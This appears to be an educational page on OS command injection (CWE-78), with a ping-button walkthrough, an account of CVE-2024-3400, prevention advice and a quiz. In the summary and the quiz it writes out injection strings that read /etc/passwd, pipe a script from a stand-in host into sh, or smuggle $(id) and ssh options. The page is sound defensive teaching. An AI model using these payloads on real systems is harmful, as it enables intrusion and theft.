<!--
  Sources:
  https://cwe.mitre.org/data/definitions/78.html (OS Command Injection)
  https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html (avoid the shell, argument arrays, allow-lists, "--")
  https://docs.python.org/3/library/subprocess.html#security-considerations (shell=True and quoting)
  Sources for the incident in Impact (Palo Alto GlobalProtect, CVE-2024-3400, April 2024):
  https://security.paloaltonetworks.com/CVE-2024-3400 (command injection in GlobalProtect, unauthenticated, root, severity 10)
  https://www.rapid7.com/blog/post/ra-cve-2024-3400-analysis/ (SESSID path traversal creates a file; the telemetry script dt_curl built its curl command by string formatting with the file name; hotfix changed that)
  https://labs.watchtowr.com/palo-alto-putting-the-protecc-in-globalprotect-cve-2024-3400/ (file created as root with an attacker-chosen name, then a telemetry job runs it in a shell command)
  https://www.theregister.com/2024/04/17/researchers_exploit_code_for/ (empty file with a custom name, root)
  https://www.securityweek.com/state-sponsored-hackers-exploit-zero-day-to-backdoor-palo-alto-networks-firewalls/ (Volexity, UTA0218, exploitation back to 26 March 2024, UPSTYLE backdoor)
  https://unit42.paloaltonetworks.com/cve-2024-3400/ (Operation MidnightEclipse)
  https://www.cisa.gov/known-exploited-vulnerabilities-catalog (CVE-2024-3400 listed)
-->
# CWE-78
order: 9
name: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')
short: OS Command Injection
category: Injection
playground: cmd

## Summary
OS command injection happens when your program builds a command line out of a string, hands it to a shell, and some of that string came from the user. The shell is a very eager assistant: it doesn't just run "the command", it reads the *whole* line and does everything it says. `;` means "and then run this", `&&` and `||` chain commands, `|` pipes into another program, and `$( )` or backticks mean "run this first and paste in the result". If a user can type those characters into your string, they're writing the to-do list.

A walk-through: a network dashboard has a handy "ping a host" button. The server runs `ping -c 1 <host>` with whatever the form sent. Alice types `8.8.8.8` and sees four lines of ping output. Mallory types this instead:

`8.8.8.8; cat /etc/passwd`

The shell receives `ping -c 1 8.8.8.8; cat /etc/passwd`, runs the ping, then dutifully runs `cat` and prints the result into the page. Next she tries `8.8.8.8 && curl https://evil.example/x.sh | sh`, and now the server is downloading and running her script. Nothing was "hacked" in the usual sense: the program did exactly what the string said. The string just had a co-author.

The tempting fix is to filter the scary characters, and that's where it usually goes wrong. Block `;` and Mallory uses `|`, a newline (`%0a` in a URL), `$(...)` or backticks; quote the value and she closes your quote. The fix that holds is to not involve a shell at all: start `ping` directly with a list of arguments, so `8.8.8.8; cat /etc/passwd` is just one strange hostname that ping refuses to resolve.

## Impact
The attacker runs any command they like on the server, with the application's privileges: read secrets and config files, plant a backdoor, pivot into the internal network, or delete things. Even when the output isn't shown ("blind" injection), attackers confirm it with `sleep 10` or by making the server call out to a host they control. It's consistently near the top of the CWE Top 25 and of exploited-in-the-wild lists, because a single bug is often a complete takeover.

A real incident: in April 2024 Palo Alto Networks disclosed CVE-2024-3400, a maximum-severity (10.0) command injection in the GlobalProtect VPN feature of its PAN-OS firewalls. Volexity found that a likely state-backed group it calls UTA0218 had been exploiting it since at least 26 March 2024 and used it to deploy a Python backdoor Volexity calls UPSTYLE; Unit 42 named the campaign Operation MidnightEclipse. The bug was a two-step classic. First, the session cookie was used as part of a file path without checking it, so an attacker could create an empty file, as root, with a name of their choosing. Second, a telemetry script later built a `curl` command by pasting file names into a string and ran it through a shell. So the attacker simply named a file after the commands they wanted, and the firewall ran them as root. The device meant to keep attackers out ended up taking orders from a file name.

## Prevention
- Avoid running external programs when a library can do the job (an HTTP client instead of `curl`, an image library instead of shelling out to `convert`).
- If you must run a program, start it directly with an argument array and no shell: `subprocess.run([...])`, `execFile`, `ProcessBuilder(...)`, `exec.Command(...)`, `ArgumentList`, `posix_spawnp`.
- Don't reintroduce the shell by the back door: no `shell=True`, `exec()`, `system()`, `sh -c "..."` or `cmd.exe /c` with user data in the string.
- Validate input against a strict allow-list (for example a hostname pattern that can't start with `-`), and put `--` before user values so they can't become options.
- Treat data that *looks* internal as untrusted too: file names, database values and header values can all have been chosen by an attacker earlier.
- Don't rely on blocklists or hand-written escaping; if a shell is truly unavoidable, use the platform's quoting function (`shlex.quote`) on every value and pass it as a single argument.
- Run the process with the least privilege and a timeout, so a mistake costs less.

## Quiz
Q: Which of these runs `ping` safely with a user-supplied `host`?
- [ ] `os.system("ping -c 1 " + host)`
- [ ] `subprocess.run(f"ping -c 1 {host}", shell=True)`
- [x] `subprocess.run(["ping", "-c", "1", "--", host])`
- [ ] `subprocess.run("ping -c 1 " + host.replace(";", ""), shell=True)`
> Only the argument list skips the shell, so `;`, `&&` and `$( )` are just characters inside one argument that `ping` can't resolve. `os.system` and `shell=True` both hand the whole string to `/bin/sh`. Stripping `;` is a blocklist: `|`, `&&`, a newline, `$(...)` and backticks all still work.

Q: A developer rejects any `host` containing `;`, `&` or `|`. Which value still runs an extra command when the string goes through `sh -c`?
- [ ] `8.8.8.8`
- [x] `8.8.8.8$(id)` (or a newline followed by a command)
- [ ] `--help`
- [ ] `8.8.8.8 # comment`
> `$(id)`, backticks and a newline (`%0a` in a URL) contain none of the blocked characters and still run commands in the shell. That's the trouble with blocklists: the shell has more syntax than you remember to block. `--help` is an option problem, not a new command, and `#` just starts a comment. Drop the shell instead of filtering for it.

Q: The ping feature only shows "OK" or "failed", never the command's output. Is the injection still a real risk?
- [ ] No: if the attacker can't see the output, they can't do anything
- [ ] No: the exit code is the only thing returned
- [ ] Only if the server also has a file upload
- [x] Yes: commands still run; attackers confirm them with delays like `sleep 10` or by making the server call out to their own host
> Blind command injection is still full command execution. The attacker measures response time (`; sleep 10`) or has the server contact a host they control (`curl`, a DNS lookup) to see that it worked, then installs whatever they want. Hiding the output hides it from you, not from them.

Q: The code now uses an argument array with no shell. What can still go wrong?
- [x] A value starting with `-` can be read as an option by the program (argument injection)
- [ ] The shell can still interpret `;` inside the value
- [ ] Nothing: without a shell, no input can change what the program does
- [ ] The argument array is joined into a string and split on spaces again
> No shell is involved, but the program still parses its own arguments. For `ssh`, a "hostname" like `-oProxyCommand=...` is an option that runs a command. That's why an allow-list that rejects a leading `-` and the `--` end-of-options marker still matter. With no shell, `;` is inert, and APIs like `execFile` or `ProcessBuilder` pass each element as-is without re-splitting.
